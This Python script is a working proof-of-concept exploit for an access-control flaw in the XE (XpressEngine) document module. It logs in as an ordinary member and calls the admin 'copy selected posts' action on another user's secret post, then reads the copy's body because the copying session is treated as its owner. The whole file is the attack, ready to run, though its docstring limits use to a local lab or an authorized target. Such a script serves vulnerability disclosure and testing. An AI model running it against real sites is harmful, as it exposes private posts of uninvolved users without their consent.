#!/usr/bin/env python3
"""XE document module: any logged-in member can copy someone else's secret post, and the copy belongs to the copier.

Use only against a local lab you started yourself (docker-compose.yml) or a target you are authorized to test.
It leaves one copied post on the board.

  python3 poc.py http://127.0.0.1:8221 --mid qna --document-srl 900001 --board-srl 900000 \\
      --user attacker --password attacker-password
"""
import argparse
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request


def text_of(page):
    """Keep only the visible text of the HTML."""
    page = page[page.find("<body"):] if "<body" in page else page
    page = re.sub(r"<(script|style)[\s\S]*?</\1>", " ", page)
    return re.sub(r"\s+", " ", html.unescape(re.sub(r"<[^>]+>", " ", page))).strip()


def body_of(page, document_srl):
    found = re.search(r'<div class="document_%d_\d+ xe_content">([\s\S]*?)(?:<div class="document_popup_menu"|</div>)'
                      % document_srl, page)
    return text_of(found.group(1)) if found else None


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url", help="XE address (e.g. http://127.0.0.1:8221)")
    ap.add_argument("--mid", default="qna", help="board mid (default: qna)")
    ap.add_argument("--document-srl", type=int, required=True, help="number of the secret post to read")
    ap.add_argument("--board-srl", type=int, required=True, help="module_srl of the board that receives the copy")
    ap.add_argument("--user", required=True, help="ordinary member id; an email address on 1.5 and later")
    ap.add_argument("--password", required=True, help="password of that member")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def fetch(path, data=None):
        req = urllib.request.Request(base + path, data=urllib.parse.urlencode(data).encode() if data else None,
                                     headers={"Referer": base + "/"})
        try:
            with opener.open(req, timeout=30) as res:
                return res.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.read().decode("utf-8", "replace")

    def listed():
        return set(int(n) for n in re.findall(r"document_srl=(\d+)", fetch("/index.php?mid=" + args.mid)))

    fetch("/")
    fetch("/index.php", {"module": "member", "act": "procMemberLogin", "user_id": args.user, "password": args.password})
    if args.user.split("@")[0] not in text_of(fetch("/index.php?act=dispMemberInfo")):
        print("[-] Login failed (on 1.5 and later, --user takes an email address)")
        return 1
    print("[+] Logged in as %s" % args.user)

    # Control: the original must not be readable
    original = body_of(fetch("/index.php?mid=%s&document_srl=%d" % (args.mid, args.document_srl)), args.document_srl)
    if original:
        print("[!] Original %d is already readable: not a secret post, or the account has access" % args.document_srl)
    else:
        print("[*] Original %d opened directly: the body is hidden" % args.document_srl)

    # The admin feature "copy selected posts". It checks only that the caller is logged in, not the rights on each post.
    before = listed()
    answer = fetch("/index.php", {"module": "document", "act": "procDocumentManageCheckedDocument",
                                  "type": "copy", "cart": args.document_srl, "target_module": args.board_srl})
    copies = sorted(listed() - before)
    if not copies:
        print("[-] Not copied:", text_of(answer)[:80] or "(no response)")
        return 2
    copy = copies[-1]
    print("[+] A copy was created: post %d" % copy)

    # The copy was created by this session, so the session is treated as its owner
    body = body_of(fetch("/index.php?mid=%s&document_srl=%d" % (args.mid, copy)), copy)
    if not body:
        print("[-] Could not read the body of the copy")
        return 3
    print("[+] Body of the copy:")
    print("    " + body)
    return 0


if __name__ == "__main__":
    sys.exit(main())
